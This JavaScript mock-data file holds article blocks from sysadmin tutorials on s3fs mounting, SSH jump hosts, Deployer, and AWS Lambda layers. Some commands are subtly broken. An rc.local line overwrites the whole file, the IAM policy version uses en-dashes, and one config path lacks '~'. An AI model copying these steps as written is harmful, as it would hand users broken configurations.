export const mockArticleDetails = [
  {
    "_id": {
      "$oid": "672a588a618bc4530d83143d"
    },
    "type": "text",
    "asc_index": 3,
    "title": "",
    "value": "In this tutorial, I would make it cover for both Centos and Ubuntu.",
    "before_description": "",
    "after_description": "",
    "updatedAt": {
      "$date": "2024-11-05T17:41:20.146Z"
    },
    "createdAt": {
      "$date": "2024-11-05T17:40:26.693Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:09:44.706Z"
    }
  },
  {
    "_id": {
      "$oid": "672a58ca618bc4530d83143e"
    },
    "type": "text",
    "asc_index": 4,
    "title": "Step : 1",
    "value": "yum update all",
    "before_description": "Update the System",
    "after_description": "",
    "updatedAt": {
      "$date": "2024-11-05T17:43:35.776Z"
    },
    "createdAt": {
      "$date": "2024-11-05T17:41:30.169Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:10:54.244Z"
    }
  },
  {
    "_id": {
      "$oid": "672a5951618bc4530d83143f"
    },
    "type": "image",
    "asc_index": 5,
    "title": "xxxxx",
    "value": "airbasket-app.png",
    "before_description": "cimg",
    "after_description": "c",
    "updatedAt": {
      "$date": "2024-11-15T18:24:57.258Z"
    },
    "createdAt": {
      "$date": "2024-11-05T17:43:45.835Z"
    },
    "deletedAt": {
      "$date": "2024-11-15T18:24:57.258Z"
    }
  },
  {
    "_id": {
      "$oid": "672a5bef618bc4530d831440"
    },
    "type": "code",
    "asc_index": 6,
    "title": "Step : 2",
    "value": "sudo yum install automake fuse fuse-devel gcc-c++ git libcurl-devel libxml2-devel make openssl-devel",
    "before_description": "Install the dependencies\nFor CentOS or Red Hat",
    "after_description": "",
    "updatedAt": {
      "$date": "2024-11-05T17:54:55.592Z"
    },
    "createdAt": {
      "$date": "2024-11-05T17:54:55.592Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:12:21.655Z"
    }
  },
  {
    "_id": {
      "$oid": "672a5c09618bc4530d831441"
    },
    "type": "command",
    "asc_index": 7,
    "title": "",
    "value": "sudo apt-get install automake autotools-dev fuse g++ git libcurl4-gnutls-dev libfuse-dev libssl-dev libxml2-dev make pkg-config",
    "before_description": "For Ubuntu or Debian",
    "after_description": "",
    "updatedAt": {
      "$date": "2024-11-05T17:55:21.692Z"
    },
    "createdAt": {
      "$date": "2024-11-05T17:55:21.692Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:12:51.756Z"
    }
  },
  {
    "_id": {
      "$oid": "672b781f0c4dd879796fd5c1"
    },
    "type": "text",
    "asc_index": 0,
    "title": "",
    "value": "Normally we have to ssh login to our gateway server first.\nThen We have to login again to our webserver from our gateway server. \nSO we should skip to logging into our jump server manually. \nOK, Here we go!",
    "before_description": "",
    "after_description": "",
    "updatedAt": {
      "$date": "2024-11-06T14:07:27.285Z"
    },
    "createdAt": {
      "$date": "2024-11-06T14:07:27.285Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:03:42.572Z"
    }
  },
  {
    "_id": {
      "$oid": "672b782b0c4dd879796fd5c2"
    },
    "type": "command",
    "asc_index": 1,
    "title": "Normal ssh login",
    "value": "ssh -i ~/key/jumpserver.pem ec2-user@xxx.xxx.xxx.xxx",
    "before_description": "",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-06T14:07:39.628Z"
    },
    "updatedAt": {
      "$date": "2024-11-06T14:07:39.628Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:04:54.874Z"
    }
  },
  {
    "_id": {
      "$oid": "672b79b1a1e80c7f92309f82"
    },
    "type": "text",
    "asc_index": 0,
    "title": "Why Serverless: A Game-Changer in Cloud Computing  The landscape of cloud computing has evolved significantly over the past decade, and one of the most transformative shifts has been the rise of Serverless Computing. While the name might suggest there are no servers involved, the term \"serverless\" actually refers to a model where developers don't need to manage the servers themselves. Instead, the cloud provider takes care of all infrastructure tasks such as provisioning, scaling, and maintenance. This allows developers to focus on building applications without worrying about the underlying hardware or software stack.  In this article, we’ll explore why serverless computing is becoming the go-to solution for modern software development and how it’s changing the way businesses deploy and scale applications. 1. Simplified Infrastructure Management",
    "value": "Traditionally, managing servers and infrastructure required significant effort. Developers had to provision, monitor, and maintain physical or virtual servers. As workloads increased, scaling the infrastructure and ensuring it could handle traffic spikes were critical concerns. With serverless computing, the cloud provider takes care of all these tasks. You no longer need to worry about provisioning servers, configuring load balancers, or dealing with scaling issues.\n\nIn the serverless model, the cloud provider automatically scales the application based on demand. For example, if your application experiences a sudden increase in traffic, the platform automatically allocates more resources to handle the load. When the traffic subsides, resources are scaled down. This \"auto-scaling\" eliminates the need for manual intervention, freeing developers to focus on writing code.",
    "before_description": "",
    "after_description": "",
    "updated_at": {
      "$date": "2024-11-10T18:03:39.344Z"
    },
    "createdAt": {
      "$date": "2024-11-06T14:14:09.438Z"
    }
  },
  {
    "_id": {
      "$oid": "672b79bea1e80c7f92309f83"
    },
    "type": "text",
    "asc_index": 1,
    "title": "2. Cost Efficiency – Pay for What You Use",
    "value": "One of the most attractive features of serverless computing is its cost model. Instead of paying for idle server time or over-provisioning infrastructure to handle peak loads, serverless platforms charge you only for the resources you actually use. This means you don’t have to maintain servers running all the time, and you pay only for the execution time of your functions or processes.\n\nFor example, with serverless computing platforms like AWS Lambda, you’re billed based on the number of requests and the compute time consumed by your functions. This is a significant shift from traditional models where you might have to pay for server uptime, even when it’s not fully utilized. For startups and smaller companies with unpredictable traffic, this can lead to substantial cost savings.",
    "before_description": "",
    "after_description": "",
    "updatedAt": {
      "$date": "2024-11-06T14:14:22.144Z"
    },
    "createdAt": {
      "$date": "2024-11-06T14:14:22.144Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:03:41.579Z"
    }
  },
  {
    "_id": {
      "$oid": "672b7ccac811fd09f405bb60"
    },
    "type": "text",
    "asc_index": 0,
    "title": "Tabel of Content :",
    "value": "<ul><li>Generate ssh on terminal</li><li>Manage ssh access in cPanel</li><li>Test ssh connection</li></ul>",
    "before_description": "",
    "after_description": "",
    "updatedAt": {
      "$date": "2024-11-06T14:27:22.754Z"
    },
    "createdAt": {
      "$date": "2024-11-06T14:27:22.754Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:39:50.817Z"
    }
  },
  {
    "_id": {
      "$oid": "672b7ccfc811fd09f405bb61"
    },
    "type": "image",
    "asc_index": 1,
    "title": "Generate ssh on terminal",
    "value": "generate-ssh-key-command-line.png",
    "before_description": "Open your terminal and generate ssh key with this command \"ssh-keygen -t rsa -C youremail@demo.com\"",
    "after_description": "you will get 2 files ( private and public key ). we have to import these keys to our cpanel. let's go to cpanel.",
    "updatedAt": {
      "$date": "2024-11-06T14:27:27.214Z"
    },
    "createdAt": {
      "$date": "2024-11-06T14:27:27.214Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:41:10.409Z"
    }
  },
  {
    "_id": {
      "$oid": "672b7f11d76dd91469c5811e"
    },
    "type": "command",
    "asc_index": 0,
    "title": "1. Setting Up a Node.js Project with Jest",
    "value": "mkdir nodejs-jest-tutorial\ncd nodejs-jest-tutorial\nnpm init -y",
    "before_description": "Let's start from the beginning by setting up a basic Node.js project with Jest.\n\nStep 1: Initialize the Node.js Project\n\nOpen your terminal and navigate to the folder where you want your project.",
    "after_description": "This creates a new package.json file in your project folder.",
    "created_at": {
      "$date": "2024-11-06T14:37:05.806Z"
    },
    "updated_at": {
      "$date": "2024-11-06T15:58:54.199Z"
    },
    "updatedAt": {
      "$date": "2024-11-14T17:06:03.335Z"
    }
  },
  {
    "_id": {
      "$oid": "672cf3088fad1dcc23801140"
    },
    "type": "command",
    "asc_index": 5,
    "title": "Step : 3",
    "value": "git clone https://github.com/s3fs-fuse/s3fs-fuse.git",
    "before_description": "Clone s3fs source code from git",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-07T17:04:08.199Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:13:31.012Z"
    }
  },
  {
    "_id": {
      "$oid": "672cf43f8fad1dcc23801142"
    },
    "type": "command",
    "asc_index": 0,
    "title": "Installation",
    "value": "curl -LO https://deployer.org/deployer.phar\nmv deployer.phar /usr/local/bin/dep\nchmod +x /usr/local/bin/dep\ncd your-project-direction\ndep init",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-07T17:09:19.889Z"
    },
    "updated_at": {
      "$date": "2024-11-10T13:18:54.566Z"
    }
  },
  {
    "_id": {
      "$oid": "672cf46b8fad1dcc23801143"
    },
    "type": "image",
    "asc_index": 1,
    "title": "Understanding Deployment Process",
    "value": "deployment-process1.png",
    "before_description": "Flow is very simple. first ssh login to servers then git clone and make some instruction.",
    "after_description": "In this diagram, we have multi production servers and multi testing server.",
    "created_at": {
      "$date": "2024-11-07T17:10:03.599Z"
    },
    "updated_at": {
      "$date": "2024-11-10T13:13:06.114Z"
    }
  },
  {
    "_id": {
      "$oid": "672cf4938fad1dcc23801144"
    },
    "type": "code",
    "asc_index": 2,
    "title": "Define Servers (hosts)",
    "value": "Host *\n  IdentitiesOnly yes\n\nHost gatewayServer\n    HostName xxx.xxx.xxx.xxx\n    User ec2-user\n    ForwardAgent yes\n    IdentityFile ~/ssh/key/gatewayServer.pem\n\nhost production-svr1\n  HostName  10.0.1.12\n  User ec2-user\n  ForwardAgent yes\n  IdentityFile  ~/ssh/key/productionsvr.pem\n  ProxyCommand ssh -W %h:%p gatewayServer\n\nhost production-svr2\n  HostName  10.0.1.13\n  User ec2-user\n  ForwardAgent yes\n  IdentityFile  ~/ssh/key/productionsvr.pem\n  ProxyCommand ssh -W %h:%p gatewayServer\n\nhost testing-svr1\n  HostName  10.0.1.14\n  User ec2-user\n  ForwardAgent yes\n  IdentityFile  ~/ssh/key/testingsvr.pem\n  ProxyCommand ssh -W %h:%p gatewayServer\n\nhost testing-svr2\n  HostName  10.0.1.15\n  User ec2-user\n  ForwardAgent yes\n  IdentityFile  ~/ssh/key/testingsvr.pem\n  ProxyCommand ssh -W %h:%p gatewayServer",
    "before_description": "To connect to remote host we need to specify IP address, identity key or private key. \nWe can add our identity key directly into host definition, but better to put it in ~/.ssh/config file:",
    "after_description": "\"ForwardAgent yes\" is the meaning of forwarding ssh agent. \nssh login flow ( ssh from localhost to => gateway => production/testing servers ).\nwe use gatewayServer as jump server.",
    "created_at": {
      "$date": "2024-11-07T17:10:43.921Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:21:10.123Z"
    }
  },
  {
    "_id": {
      "$oid": "672cf4bb8fad1dcc23801145"
    },
    "type": "code",
    "asc_index": 3,
    "title": "Define Stages",
    "value": "<?php\n\nnamespace Deployer;\n\nrequire 'recipe/common.php';\n\n/*\nProduction servers\nproduction-svr1: 10.0.1.12\nproduction-svr1: 10.0.1.13\n\nTesting servers\ntesting-svr1: 10.0.1.14\ntesting-svr1: 10.0.1.15\n*/\n\nhost('production-svr1','production-svr2')\n    ->stage('production')\n    ->user('ec2-user');\n    \nhost('testing-svr1','testing-svr2')\n    ->stage('testing')\n    ->user('ec2-user');",
    "before_description": "Define production and testing stage as the following code. \"deployer.php\"",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-07T17:11:23.134Z"
    },
    "updated_at": {
      "$date": "2024-11-10T13:21:06.248Z"
    }
  },
  {
    "_id": {
      "$oid": "672cf50f8fad1dcc23801146"
    },
    "type": "code",
    "asc_index": 4,
    "title": "Define Tasks and variables",
    "value": "<?php\n\nnamespace Deployer;\n\nrequire 'recipe/common.php';\n\n/*\nProduction servers\nproduction-svr1: 10.0.1.12\nproduction-svr1: 10.0.1.13\n\nTesting servers\ntesting-svr1: 10.0.1.14\ntesting-svr1: 10.0.1.15\n*/\n\nhost('production-svr1','production-svr2')\n    ->stage('production')\n    ->user('ec2-user')\n    ->set('deploy_path','/var/www/html/production');\n    \nhost('testing-svr1','testing-svr2')\n    ->stage('testing')\n    ->user('ec2-user')\n    ->set('deploy_path','/var/www/html/testing')\n\ntask('pwdCommand', function () {\n        cd('{{deploy_path}}');\n        $msg = run(\"pwd\");\n        writeln($msg);\n    });",
    "before_description": "In this example, I will execute \"pwd\" command on the servers and use the \"deploy_path\" variable.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-07T17:12:47.571Z"
    },
    "updated_at": {
      "$date": "2024-11-10T13:21:11.317Z"
    }
  },
  {
    "_id": {
      "$oid": "672cf5358fad1dcc23801147"
    },
    "type": "command",
    "asc_index": 5,
    "title": "",
    "value": "$ dep pwdCommand -- production\nExecuting task pwdCommand\n/var/www/html/production\n/var/www/html/production\nOk",
    "before_description": "OutPut",
    "after_description": "for the next, let's study why \"Demo - Public subnet\" become \"public\". why?",
    "created_at": {
      "$date": "2024-11-07T17:13:25.416Z"
    },
    "updated_at": {
      "$date": "2024-11-10T13:21:17.662Z"
    }
  },
  {
    "_id": {
      "$oid": "672cf5718fad1dcc23801148"
    },
    "type": "text",
    "asc_index": 6,
    "title": "Group the Tasks",
    "value": "<ul>\n<li>git:clone</li>\n<li>git:pull</li>\n<li>apache:restart</li>\n<li>success : output success message</li>\n</ul>",
    "before_description": "In this example, We would deine 4 tasks to deploy to our stages ( production, testing )",
    "after_description": "we will not execute all task one by one from the terminal. we will execute only one time. so we have to group the tasks.",
    "created_at": {
      "$date": "2024-11-07T17:14:25.303Z"
    },
    "updated_at": {
      "$date": "2024-11-10T13:21:23.578Z"
    }
  },
  {
    "_id": {
      "$oid": "6730c95f43e690185b4394ed"
    },
    "type": "image",
    "asc_index": 2,
    "title": "Manage ssh access in cPanel",
    "value": "ssh-access-cpanel.png",
    "before_description": "Login to your cpanel and search \"SSH Acces\". please refer this screen shoot.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T14:55:27.975Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:55:27.975Z"
    }
  },
  {
    "_id": {
      "$oid": "6730c98a43e690185b4394ee"
    },
    "type": "image",
    "asc_index": 3,
    "title": "",
    "value": "manage-ssh-keys-cpanel.png",
    "before_description": "Click on Manage SSH Keys",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T14:56:10.055Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:56:10.055Z"
    }
  },
  {
    "_id": {
      "$oid": "6730c9a143e690185b4394ef"
    },
    "type": "image",
    "asc_index": 4,
    "title": "",
    "value": "import-ssh-key-cpanel.png",
    "before_description": "Click Import Key",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T14:56:33.929Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:56:33.929Z"
    }
  },
  {
    "_id": {
      "$oid": "6730c9bf43e690185b4394f0"
    },
    "type": "image",
    "asc_index": 5,
    "title": "",
    "value": "import-ssh-private-public-key-to-cpanel.png",
    "before_description": "import your private key and public key as the following screen shoot.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T14:57:03.293Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:57:03.293Z"
    }
  },
  {
    "_id": {
      "$oid": "6730c9d943e690185b4394f1"
    },
    "type": "image",
    "asc_index": 6,
    "title": "",
    "value": "check-import-ssh-key-cpanel.png",
    "before_description": "our key will be added as the following screen shoot.",
    "after_description": "but our key can not be used until we authorize it.",
    "created_at": {
      "$date": "2024-11-10T14:57:29.137Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:57:29.137Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ca1243e690185b4394f2"
    },
    "type": "command",
    "asc_index": 7,
    "title": "Test ssh connection",
    "value": "ssh -i demo cpanelusername@server-ip",
    "before_description": "From now we can access our server through ssh connection.\npls login to your server with the following command.",
    "after_description": "ok finished.",
    "created_at": {
      "$date": "2024-11-10T14:58:26.040Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:58:26.040Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ca2643e690185b4394f3"
    },
    "type": "text",
    "asc_index": 8,
    "title": "",
    "value": "Thank you for taking the time to read my article. \nI hope you find it helpful. \nPlease feel free to reach out if you have any questions or would like to discuss further.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T14:58:46.173Z"
    },
    "updated_at": {
      "$date": "2024-11-10T14:58:46.173Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cbcd43e690185b4394f4"
    },
    "type": "command",
    "asc_index": 2,
    "title": "",
    "value": "vi /.ssh/config",
    "before_description": "Let's log in using the shortcut. \nWe need to create a configuration file, so please modify or create the ~/.ssh/config file.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:05:49.125Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:10:32.205Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cc0843e690185b4394f5"
    },
    "type": "code",
    "asc_index": 3,
    "title": "~/.ssh/config",
    "value": "Host *\n  IdentitiesOnly yes\n\nHost jumpserver\n    HostName xxx.xxx.xxx.xxx\n    User ec2-user\n    IdentityFile ~/key/jumpserver.pem\n\nhost webserver\n  HostName  yyy.yyy.yyy.yyy\n  User ec2-user\n  IdentityFile  ~/key/webserver.pem\n  ProxyCommand ssh -W %h:%p jumpserver",
    "before_description": "Put the following code into your ~/.ssh/config file and save it.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:06:48.164Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:11:59.177Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cc2243e690185b4394f6"
    },
    "type": "command",
    "asc_index": 4,
    "title": "Test your config jump server",
    "value": "ssh jumpserver",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:07:14.703Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:07:14.703Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cc3c43e690185b4394f7"
    },
    "type": "text",
    "asc_index": 5,
    "title": "",
    "value": "I hope this article would help your need.\nThank you for taking the time to read my article. I hope you find it helpful. Please feel free to reach out if you have any questions or would like to discuss further.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:07:40.773Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:07:40.773Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ce7f43e690185b4394f8"
    },
    "type": "text",
    "asc_index": null,
    "title": "What is Lambda?",
    "value": "Lambda is ServerLess Compute Service that lets you run code without provisioning or managing servers. \nLambda runs your function only when needed and scales automatically. \nYou can invoke your Lambda functions using the Lambda API, or Lambda can run your functions in response to events from other AWS services.",
    "before_description": null,
    "after_description": null,
    "created_at": {
      "$date": "2024-11-10T15:17:19.924Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:17:19.924Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ceb343e690185b4394f9"
    },
    "type": "text",
    "asc_index": 1,
    "title": "What is Lambda Layer?",
    "value": "A layer can contain libraries, a custom runtime, data, or configuration files.\nLayers promote code sharing and separation of responsibilities so that you can iterate faster on writing business logic.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:18:11.805Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:18:11.805Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cee743e690185b4394fa"
    },
    "type": "text",
    "asc_index": 2,
    "title": "How to create lambda with layer.",
    "value": "<ul>\n<li>Step 1 : Create Layer and Deploy Layer.</li>\n<li>Step 2 : Create Lambda Function and Deploy.</li>\n</ul>",
    "before_description": "Story : I will create CustomDateFormat funcion in lambda layer. \nthen I will use these CustomDateFormat function from lambda function. ",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:19:03.058Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:19:03.058Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cf3143e690185b4394fb"
    },
    "type": "image",
    "asc_index": 3,
    "title": "Step 1 : Create Layer and Deploy Layer.",
    "value": "create-lambda-layer.png",
    "before_description": "Go to Lambda dashboard and then search and click on \"layers\" from the right navigation bar.\nThen click \"Create Layer\" button as the following screen shoot picture.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:20:17.077Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:20:17.077Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cf6f43e690185b4394fc"
    },
    "type": "code",
    "asc_index": 4,
    "title": "",
    "value": "const options = {\n    hour:\"numeric\",\n    minute:\"numeric\", \n    weekday: 'long', \n    year: 'numeric', \n    month: 'long', \n    day: 'numeric' \n};\n\nexports.customDateFormatFunction = (dateObj) => {\n    // TODO implement\n    return new Date(dateObj).toLocaleDateString(\"en-US\", options);\n};",
    "before_description": "let write some codes in file \"customDateFormatFunction\" . so create \"customDateFormat.js\" file and write the following code.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:21:19.275Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:21:19.275Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cf9443e690185b4394fd"
    },
    "type": "image",
    "asc_index": 5,
    "title": "",
    "value": "create-layer.png",
    "before_description": "then zip your file and upload your zip file to lambda layer as the following screen shoot.",
    "after_description": "now our layer is ready to use. so it is time to create lambda function.",
    "created_at": {
      "$date": "2024-11-10T15:21:56.693Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:21:56.693Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cfc843e690185b4394fe"
    },
    "type": "code",
    "asc_index": 6,
    "title": "Step 2 : Create Lambda Function and Deploy.",
    "value": "Function name : DemoFunction\nRuntime : Node.js 14.x",
    "before_description": "on the left navigation bar of your aws dashboard, there is \"Functions\" under AWS Lambda. \nclick on it to create new our function.",
    "after_description": "then click \"Create function\". \nafter we created the function, we will get the DemoFunction on list. \nclick on it then scroll down to bottom to choose the layer and layer's version.",
    "created_at": {
      "$date": "2024-11-10T15:22:48.295Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:24:51.255Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cfd843e690185b4394ff"
    },
    "type": "image",
    "asc_index": 7,
    "title": "",
    "value": "add-layer.png",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:23:04.828Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:23:04.828Z"
    }
  },
  {
    "_id": {
      "$oid": "6730cffd43e690185b439500"
    },
    "type": "code",
    "asc_index": 8,
    "title": "Code for our DemoFunction.",
    "value": "const {customDateFormatFunction} = require('/opt/customDateFormat.js');\n\nexports.handler = async (event) => {\n    // TODO implement\n\n    const response = {\n        statusCode: 200,\n        body: JSON.stringify(customDateFormatFunction(new Date())),\n    };\n\n    return response;\n};",
    "before_description": "It is time to modify the index.js code with tthe following code.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:23:41.561Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:23:41.561Z"
    }
  },
  {
    "_id": {
      "$oid": "6730d02a43e690185b439501"
    },
    "type": "text",
    "asc_index": 9,
    "title": "Conclusion",
    "value": "we can install node module to both of function and layers.\nBut we do not need to install every node module to all functions. \nwe have to install node moudle to layer.\ninstall node_module to functions : no (you can , if you wish)\nInstall node_mudule to layers : yes ",
    "before_description": "",
    "after_description": "Thank you for reading my articles",
    "created_at": {
      "$date": "2024-11-10T15:24:26.478Z"
    },
    "updated_at": {
      "$date": "2024-11-10T15:24:26.478Z"
    }
  },
  {
    "_id": {
      "$oid": "6730d16743e690185b439502"
    },
    "type": "text",
    "asc_index": 2,
    "title": "3. Faster Time to Market",
    "value": "In the traditional cloud or on-premises environments, building and deploying applications often involves configuring servers, deploying code, and managing environments. These processes can take a significant amount of time, especially as you scale your infrastructure.\n\nServerless computing accelerates development by abstracting away the underlying infrastructure. Developers can focus solely on writing and deploying the code, while the cloud provider handles the scaling, monitoring, and maintenance. This results in faster time to market, as developers can quickly iterate, deploy new features, and roll back changes with minimal friction.\n\nFurthermore, many serverless platforms offer built-in integrations with other cloud services (e.g., databases, storage, and messaging services), enabling you to build sophisticated applications with minimal effort.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:29:43.710Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:03:43.611Z"
    }
  },
  {
    "_id": {
      "$oid": "6730d17e43e690185b439503"
    },
    "type": "text",
    "asc_index": 3,
    "title": "4. Built-in High Availability",
    "value": "In traditional server-based architectures, achieving high availability and fault tolerance often requires complex configurations, multiple server instances, and load balancing. This can be time-consuming and costly to set up and maintain.\n\nServerless platforms inherently provide high availability and fault tolerance. Since the cloud provider runs your application on multiple redundant servers, it can automatically recover from failures without manual intervention. This means that you don’t need to worry about configuring failover systems or maintaining uptime guarantees for your application.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T15:30:06.289Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:03:45.544Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dbd743e690185b439504"
    },
    "type": "command",
    "asc_index": 6,
    "title": "Step : 4",
    "value": "cd s3fs-fuse\n./autogen.sh\n./configure --prefix=/usr --with-openssl\nmake\nsudo make install",
    "before_description": "Compile and install s3fs",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T16:14:15.410Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:14:53.387Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dc5143e690185b439505"
    },
    "type": "text",
    "asc_index": 7,
    "title": "Step : 5",
    "value": "Go to AWS Menu -> Your AWS Account Name -> My Security Credentials.\nHere your IAM console will appear. \nYou have to go to Users > Your Account name and under permissions Tab, check whether you have sufficient access on S3 bucket.\nIf not, you can manually assign an existing  \\u00e2\\u20ac\\u0153S3 Full-Access\\u00e2\\u20ac\\u009d policy or create a new policy with sufficient permissions.",
    "before_description": "Getting key and secret for s3 bucket",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T16:16:17.128Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:16:17.128Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dc9b43e690185b439506"
    },
    "type": "code",
    "asc_index": 8,
    "title": "Step : 6",
    "value": "{\n    \"Version\": \"2012–10–17\",\n    \"Statement\": [\n        {\n            \"Effect\": \"Allow\",\n            \"Action\": [\n                \"s3:GetBucketLocation\",\n                \"s3:ListAllMyBuckets\"\n            ],\n            \"Resource\": \"arn:aws:s3:::*\"\n        },\n        {\n            \"Effect\": \"Allow\",\n            \"Action\": [\n                \"s3:ListBucket\"\n            ],\n            \"Resource\": [\n                \"arn:aws:s3:::your-s3-bucket\"\n            ]\n        },\n        {\n            \"Effect\": \"Allow\",\n            \"Action\": [\n                \"s3:PutObject\",\n                \"s3:GetObject\",\n                \"s3:DeleteObject\"\n            ],\n            \"Resource\": [\n                \"arn:aws:s3:::your-s3-bucket/*\"\n            ]\n        }\n    ]\n}",
    "before_description": "Please skip \"step : 6\", if your key and secret has the \"S3 Full-Access\"\nyou can create policy with the following code in ur IAM policy.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T16:17:31.398Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:17:31.398Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dcd743e690185b439507"
    },
    "type": "code",
    "asc_index": 9,
    "title": "Step : 7",
    "value": "Your_accesskey:Your_secretkey",
    "before_description": "Create a file to store s3 key and secret\nFor this tutorial. I created \"/etc/s3key\"\nsave your key and secret as the following.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T16:18:31.061Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:18:31.061Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dcfb43e690185b439508"
    },
    "type": "command",
    "asc_index": 10,
    "title": "Step : 8",
    "value": "sudo chmod 640 /etc/s3key",
    "before_description": "Set the permission into /etc/s3key file",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T16:19:07.175Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:19:07.175Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dd2b43e690185b439509"
    },
    "type": "command",
    "asc_index": 11,
    "title": "Step : 9",
    "value": "mkdir /var/www/media",
    "before_description": "It is time to mount. we have finished collecting necessary things. \nFor this tutorial we will mount our s3 backet to /var/www/media directory. \nFirstly, we have to create directory.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T16:19:55.028Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:19:55.028Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dd4043e690185b43950a"
    },
    "type": "command",
    "asc_index": 12,
    "title": "",
    "value": "s3fs your_bucket -o use_cache=/tmp -o allow_other -o uid=1001 -o mp_umask=002 -o multireq_max=5 /var/www/media",
    "before_description": "After we have created the direction, we have to mount with the following command.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T16:20:16.196Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:20:16.196Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dd5f43e690185b43950b"
    },
    "type": "code",
    "asc_index": 13,
    "title": "Step : 10",
    "value": "echo \"$(which s3fs) your_bucket-o use_cache=/tmp -o allow_other -o uid=1001 -o mp_umask=002 -o multireq_max=5 /var/www/media\">/etc/rc.local",
    "before_description": "Auto Remount after reboot the system",
    "after_description": "or",
    "created_at": {
      "$date": "2024-11-10T16:20:47.014Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:20:47.014Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dd8543e690185b43950c"
    },
    "type": "command",
    "asc_index": 14,
    "title": "",
    "value": "~ which s3fs\n-> /usr/local/bin/s3fs\n~ vi /etc/rc.local\n-> /usr/local/bin/s3fs your_bucket-o use_cache=/tmp -o allow_other -o uid=1001 -o mp_umask=002 -o multireq_max=5 /var/www/media",
    "before_description": "",
    "after_description": "",
    "created_at": {
